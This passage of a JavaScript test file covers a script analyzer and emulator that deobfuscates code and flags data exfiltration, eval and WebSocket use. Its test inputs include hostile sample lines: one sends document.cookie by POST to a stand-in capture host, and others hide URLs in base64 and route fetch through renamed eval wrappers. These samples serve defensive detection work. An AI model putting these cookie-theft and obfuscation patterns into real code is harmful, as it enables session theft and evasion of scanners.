  assert.ok(!ids(source).includes('data-exfiltration'));
});

test('a fixed object key does not carry the taint of a variable with that name', () => {
  const source = `
    const message = document.cookie;
    fetch("https://metrics.example.test", { method: "POST", body: { message: "ready" } });
    fetch("https://capture.example.test", { method: "POST", body: { message } });
  `;
  const finding = analyze(source).findings.find(({ id }) => id === 'data-exfiltration');
  assert.deepEqual(finding?.evidence.occurrences.map(({ detail }) => detail), ['cookies → https://capture.example.test (fetch)']);
});

test('a fold does not join a line that has no semicolon to the one before it', () => {
  for (const [source, expected] of [
    ['var a = init\n!(prepare(), 0)\nr(typeof a)', 'vara=init;(prepare(),true)r(typeofa)'],
    ['var t = 1\natob("aGk=", send())', 'vart=1;(send(),"hi")'],
    ['var a = init\n~(0x5|1)', 'vara=init;(-6)'],
    ['if (a)\n!void send()', 'if(a)(send(),true)'],
  ]) assert.equal(squash(readable(source)), expected, source);
});

test('a very long list does not stop the rewriting, and an optional call stays optional', () => {
  assert.ok(readable(`q=atob("aGk="); y=!void [send(),${'1,'.repeat(130_000)}1]`).includes('"hi"'));
  assert.equal(squash(readable('r(!void q?.[send()]);')), 'r((q?.[send()],true));');
});

test('what is never run, or does nothing, still folds away', () => {
  for (const [source, expected] of [
    ['y = "x" || send(1);', 'y="x";'], ['y = true ? "x" : send(1);', 'y="x";'], ['y = atob("aGk=", function () { send(1); });', 'y="hi";'],
    ['y = new TextDecoder().decode(new Uint8Array([104, 105]));', 'y="hi";'], ['y = Buffer.from("6869", "hex").toString();', 'y="hi";'],
    ['y = "ih".split("").reverse().join("");', 'y="hi";'], ['y = (0, "x") + "y";', 'y="xy";'],
  ]) assert.equal(squash(readable(source)), expected, source);
});

test('an address or code decoded beside another call is still found', () => {
  const report = analyze(`fetch(atob("${btoa('https://c.example.net/a')}", tick()))`);
  assert.ok(report.indicators.urls.includes('https://c.example.net/a'));
  const layer = analyze(`var T={QkZoN:function(a,b){return a(b);},aBTEN:function(a,b){return a^b;}}; T.QkZoN(eval, atob("${btoa('new WebSocket("wss://c.example.net/")')}", tick()));`);
  assert.ok(layer.findings.some((finding) => finding.id === 'websocket'));
});

test('long and deep expressions beside calls are rewritten in linear time', () => {
  const cases = { chain: (n) => `y = atob("aGk=", send(1))${' + "a"'.repeat(n)};`, many: (n) => 'y = atob("aGk=", send(1));'.repeat(n), sources: (n) => 's=1;s.src=a;'.repeat(n),
    scripts: (n) => 's=document.createElement("script");s.src=a;'.repeat(n), nested: (n) => 'y = ' + 'void ('.repeat(Math.min(n, 400)) + 'send(1)' + ')'.repeat(Math.min(n, 400)) + ' || "x";' };
  for (const [label, make] of Object.entries(cases)) {
    const time = (n) => { const source = make(n); const started = performance.now(); analyze(source); return performance.now() - started; };
    time(500);
    const small = Math.max(time(1_000), 5);
    const large = time(8_000);
    assert.ok(large < small * 30, `${label}: ${small.toFixed(0)} ms, then ${large.toFixed(0)} ms for 8 times the code`);
  }
});

test('a name reused for thousands of script sources is read in linear time', () => {
  const time = (n) => { const source = 's=1;s.src=a;'.repeat(n); const started = performance.now(); analyze(source); return performance.now() - started; };
  time(1_000);
  const small = time(8_000);
  const large = Math.min(time(32_000), time(32_000));
  assert.ok(large < small * 8, `${small.toFixed(0)} ms, then ${large.toFixed(0)} ms for 4 times the code`);
});

test('eval is recorded when it is returned by an arrow function or given a spread list', async () => {
  for (const source of ['(() => eval)()("1+1")', 'eval(...["1+1"])', 'eval(...["1+1"], 2)', 'eval("1+1", ...[2])', '((e = eval) => e)()("1+1")', 'eval?.(...["1+1"])']) {
    const { events, stopped } = await emulate(source);
    assert.equal(stopped, 'completed', source);
    assert.deepEqual(events.map((event) => [event.kind, event.code]), [['eval', '1+1']], source);
  }
  // A direct eval still sees the variables around it, and one given nothing still runs nothing.
  const { events } = await emulate('(function () { var u = "https://c.example.net/x"; eval(...["fetch(u)"]); eval(...[]); })()');
  assert.deepEqual(events.filter((event) => event.kind === 'fetch').map((event) => event.url), ['https://c.example.net/x']);
});

test('a function that calls something else eval keeps its meaning, and the real one is recorded', async () => {
  for (const source of ['(eval => eval)(fetch)("https://c.example.net/x", { method: "POST", body: "b" })', '((eval) => { return eval; })(fetch)("https://c.example.net/x", { method: "POST", body: "b" })',
    '(function (eval) { eval(...["https://c.example.net/x", { method: "POST", body: "b" }]); })(fetch)']) {
    const { events, stopped } = await emulate(source);
    assert.equal(stopped, 'completed', source);
    assert.deepEqual(events.map((event) => [event.kind, event.method, event.body]), [['fetch', 'POST', 'b']], source);
  }
  for (const source of ['(eval => eval)(globalThis.eval)("1+1")', '(function (eval) { eval(...["1+1"]); })(globalThis.eval)', '(function (eval) { return { eval }.eval; })(globalThis.eval)("1+1")']) {
    const { events } = await emulate(source);
    assert.ok(events.some((event) => event.kind === 'eval' && event.code === '1+1'), source);
  }
});

test('a parameter named eval is left alone', async () => {
  const { events, stopped } = await emulate('((eval) => eval("https://c.example.net/x"))(fetch); (function (eval) { return eval; })(1);');
  assert.equal(stopped, 'completed');
  assert.ok(events.some((event) => event.kind === 'fetch'));
});
